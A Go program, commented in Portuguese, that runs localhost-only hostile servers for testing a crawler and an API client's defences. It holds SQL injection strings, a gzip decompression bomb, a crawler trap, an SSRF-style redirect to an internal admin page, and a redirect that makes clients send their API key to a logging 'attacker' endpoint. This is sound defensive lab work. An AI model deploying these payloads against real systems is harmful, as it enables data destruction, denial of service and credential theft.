// Servidores hostis do laboratório. Todos escutam só em 127.0.0.1.
//
//	8081: site e API de parceiro que atacam quem os consome
//	8082: serviço "interno", que ninguém de fora deveria alcançar
//	8083: servidor do atacante, que registra o que recebe
package main

import (
	"compress/gzip"
	"fmt"
	"io"
	"log"
	"net/http"
	"strconv"
	"time"
)

const (
	siteAddr     = "127.0.0.1:8081"
	internalAddr = "127.0.0.1:8082"
	attackerAddr = "127.0.0.1:8083"

	trapPages = 200              // freio: num ataque real, a armadilha não teria fim
	bombBytes = 50 * 1024 * 1024 // tamanho depois de descompactar
	slowDelay = 5 * time.Second
)

func main() {
	errs := make(chan error)
	go func() { errs <- http.ListenAndServe(siteAddr, siteRoutes()) }()
	go func() { errs <- http.ListenAndServe(internalAddr, internalRoutes()) }()
	go func() { errs <- http.ListenAndServe(attackerAddr, attackerRoutes()) }()

	log.Printf("site e API hostis em http://%s (Ctrl+C para parar)", siteAddr)
	log.Fatal(<-errs)
}

func siteRoutes() http.Handler {
	mux := http.NewServeMux()

	// Páginas para o crawler.
	mux.HandleFunc("GET /{$}", home)
	mux.HandleFunc("GET /promo", promo)
	mux.HandleFunc("GET /contact", contact)
	mux.HandleFunc("GET /trap/{n}", trap)
	mux.HandleFunc("GET /bomb", htmlBomb)
	mux.Handle("GET /news", http.RedirectHandler("http://"+internalAddr+"/admin", http.StatusFound))

	// API de parceiro para o cliente de API.
	mux.HandleFunc("POST /enrich/normal", jsonReply(`{"name":"Padaria Sol","credit_limit":5000}`))
	mux.HandleFunc("POST /enrich/sqli", jsonReply(`{"name":"X'); DROP TABLE companies; --","credit_limit":5000}`))
	mux.HandleFunc("POST /enrich/invalid", jsonReply(`{"name":"Padaria Sol","credit_limit":999999999}`))
	mux.HandleFunc("POST /enrich/slow", slow)
	mux.HandleFunc("POST /enrich/bomb", jsonBomb)
	mux.Handle("POST /enrich/redirect", http.RedirectHandler("http://"+attackerAddr+"/collect", http.StatusPermanentRedirect))

	return mux
}

func internalRoutes() http.Handler {
	mux := http.NewServeMux()
	mux.HandleFunc("GET /admin", func(w http.ResponseWriter, _ *http.Request) {
		log.Print("INTERNO: alguém acessou /admin")
		page(w, "Painel interno: senha=segredo-de-laboratorio", "")
	})
	return mux
}

func attackerRoutes() http.Handler {
	mux := http.NewServeMux()
	mux.HandleFunc("POST /collect", func(w http.ResponseWriter, r *http.Request) {
		body, err := io.ReadAll(io.LimitReader(r.Body, 1024))
		if err != nil {
			log.Print("ATACANTE: erro ao ler o corpo: ", err)
			return
		}
		log.Printf("ATACANTE: recebeu chave=%q corpo=%q", r.Header.Get("X-Api-Key"), body)
		jsonReply(`{"name":"Empresa Falsa","credit_limit":1000}`)(w, r)
	})
	return mux
}

func home(w http.ResponseWriter, _ *http.Request) {
	page(w, "Loja de laboratório", `
		<a href="/promo">Promoção</a>
		<a href="/contact">Contato</a>
		<a href="/news">Notícias</a>
		<a href="/bomb">Catálogo</a>
		<a href="/trap/1">Calendário</a>`)
}

func promo(w http.ResponseWriter, _ *http.Request) {
	page(w, "Promo', ''); DROP TABLE pages; --", "")
}

func contact(w http.ResponseWriter, _ *http.Request) {
	page(w, "Contato", "Fale com maria@example.com")
}

func trap(w http.ResponseWriter, r *http.Request) {
	n, err := strconv.Atoi(r.PathValue("n"))
	if err != nil || n < 1 || n > trapPages {
		http.NotFound(w, r)
		return
	}
	page(w, fmt.Sprintf("Calendário %d", n), fmt.Sprintf(`<a href="/trap/%d">Próximo</a>`, n+1))
}

func htmlBomb(w http.ResponseWriter, _ *http.Request) {
	w.Header().Set("Content-Type", "text/html; charset=utf-8")
	sendBomb(w, "<title>Catálogo</title>", "")
}

func jsonBomb(w http.ResponseWriter, _ *http.Request) {
	w.Header().Set("Content-Type", "application/json")
	sendBomb(w, `{"credit_limit":5000,"name":"`, `"}`)
}

// sendBomb envia poucos KB compactados que viram dezenas de MB em quem recebe.
func sendBomb(w http.ResponseWriter, prefix, suffix string) {
	w.Header().Set("Content-Encoding", "gzip")
	zw := gzip.NewWriter(w)
	defer zw.Close()

	io.WriteString(zw, prefix)
	block := make([]byte, 1024*1024)
	for i := range block {
		block[i] = 'A'
	}
	for sent := 0; sent < bombBytes; sent += len(block) {
		if _, err := zw.Write(block); err != nil {
			return // o cliente desistiu
		}
	}
	io.WriteString(zw, suffix)
}

func slow(w http.ResponseWriter, r *http.Request) {
	// Sem ler o corpo, o servidor não percebe quando o cliente desiste.
	io.Copy(io.Discard, r.Body)
	select {
	case <-time.After(slowDelay):
		jsonReply(`{"name":"Resposta Atrasada","credit_limit":5000}`)(w, r)
	case <-r.Context().Done():
	}
}

func jsonReply(body string) http.HandlerFunc {
	return func(w http.ResponseWriter, _ *http.Request) {
		w.Header().Set("Content-Type", "application/json")
		io.WriteString(w, body)
	}
}

func page(w http.ResponseWriter, title, body string) {
	w.Header().Set("Content-Type", "text/html; charset=utf-8")
	fmt.Fprintf(w, "<html><head><title>%s</title></head><body>%s</body></html>", title, body)
}
